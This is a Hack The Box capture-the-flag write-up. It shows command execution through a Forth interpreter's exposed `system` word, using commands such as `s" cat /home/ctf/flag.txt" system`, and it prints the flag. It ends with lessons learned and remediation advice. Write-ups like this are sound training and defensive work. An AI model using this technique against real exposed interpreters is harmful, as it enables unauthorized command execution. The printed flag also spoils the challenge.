# WRITEUP :  Forklifts R Us (HTB Challenge)

**Challenge:** Forklifts R Us  
**Platform:** Hack The Box (authorized ethical-hacking lab)  
**Target:** `154.57.164.68:31687`  
**Difficulty:** Easy (3.9 / 17)  
**Flag:** `HTB{r3d3f1n3_r34l1ty_w1th_f0rth}`  
**Author:** ktito254  

---

## 1. Challenge Description

> "Something's off with the forklift firmware. The diagnostic terminal runs a Forth interpreter :  and it seems to accept more than just the standard commands."

The service exposes a management console over TCP. One menu option leads to a Forth interpreter. The hint ("accept more than just the standard commands") points to dangerous extension words being exposed in the dictionary.

---

## 2. Reconnaissance

### 2.1 Service banner

Connecting with `nc` reveals the menu:

```
--------------------------------------------------------------------------------
Forklifts R Us -- We Stack 'm High!
--------------------------------------------------------------------------------

Management console:
1. Push crates
2. Drop crates
3. Diagnostic tests
>
```

### 2.2 Menu option 3 :  Diagnostic tests

Selecting `3` produces:

```
Performing self-diagnostic checks, standby.....
Fourth error code triggered, please refer to manual how to proceed.
Use 'diag-complete' to restart forklift.
```

The session is now inside a Forth interpreter. The mention of `diag-complete` confirms we are in a Forth context (it is one of the dictionary words).

---

## 3. Forth Interpreter Analysis

### 3.1 Dictionary enumeration

Sending `words` dumps the full dictionary. Notable dangerous words present:

- `system` :  stack effect `( c-addr u -- )`, executes a string via the host shell.
- `execute`, `evaluate`, `include`, `include-file` :  runtime code evaluation.
- `read-file`, `write-file`, `open-file`, `close-file`, `delete-file` :  file I/O.
- `peek`, `poke`, `memory-*` :  raw memory access.
- `getenv`, `argc`, `argv` :  process environment access.

### 3.2 The `system` word

From Gforth documentation and prior Forth CTF knowledge (e.g. 32C3 CTF "Forth" pwn), `system` pops an address/length pair off the stack and passes it to `system()` in libc. Forth's `s" <text>"` parses a string delimited by `"` and pushes its address and length.

Therefore:

```
s" <shell command>" system
```

runs `<shell command>` via `/bin/sh -c`.

**Important caveat:** Forth's `s"..."` terminates at the first `"` character. Shell commands containing double quotes cannot be embedded directly; avoid them or use alternative quoting.

---

## 4. Exploitation

### 4.1 Verify code execution

```
s" whoami" system
```

Output:

```
ctf
```

We are running as an unprivileged user `ctf` (uid 999).

### 4.2 Enumerate the filesystem

```
s" pwd" system
# /home/ctf

s" ls -la" system
# -rw-rw-r--. 1 root root 33 Jun 21 13:13 flag.txt
# -rwxr-xr-x. 1 root root 228224 Jun 21 13:13 forklifts_r_us
```

The flag file `flag.txt` is world-readable in `/home/ctf/`.

### 4.3 Retrieve the flag

```
s" cat /home/ctf/flag.txt" system
```

Output:

```
HTB{r3d3f1n3_r34l1ty_w1th_f0rth}
```

---

## 5. Automated Solver

A short Python driver automates the full chain (banner → option 3 → `system` call → flag). See `POC.md` for the complete script.

---

## 6. Why This Works

Forth blurs the line between data and code: the interpreter reads tokens, looks them up in the dictionary, and executes their associated machine code. Because `system` is defined in the dictionary and reachable from the interactive prompt, an attacker can supply arbitrary strings that the interpreter hands to the OS shell. This is a classic "language-based sandbox escape" :  the interpreter was never intended as a security boundary, yet it exposes host capabilities directly.

---

## 7. Lessons Learned

1. **Interpreters are not sandboxes.** A Forth (or Python, Lua, etc.) REPL exposed over a network is a command-and-control channel if it exposes OS access.
2. **Audit the dictionary.** Dangerous words (`system`, `execute`, `evaluate`, file I/O) must be stripped from diagnostic or embedded builds.
3. **Forth quoting matters.** `s"..."` stops at the first `"`, which constrains payload construction but does not prevent exploitation.
4. **Defense in depth.** Even with code execution, a restricted filesystem and non-world-readable secrets limit impact.

---

## 8. Remediation

- Remove `system`, `execute`, `evaluate`, `include`, `include-file`, and file I/O words from the diagnostic Forth image.
- Authenticate and authorize access to the diagnostic console.
- Run the interpreter in a container/seccomp sandbox with no shell and a read-only filesystem.
- Set `flag.txt` (and equivalent production secrets) to `chmod 600` owned by root.
- Log all diagnostic sessions for audit.
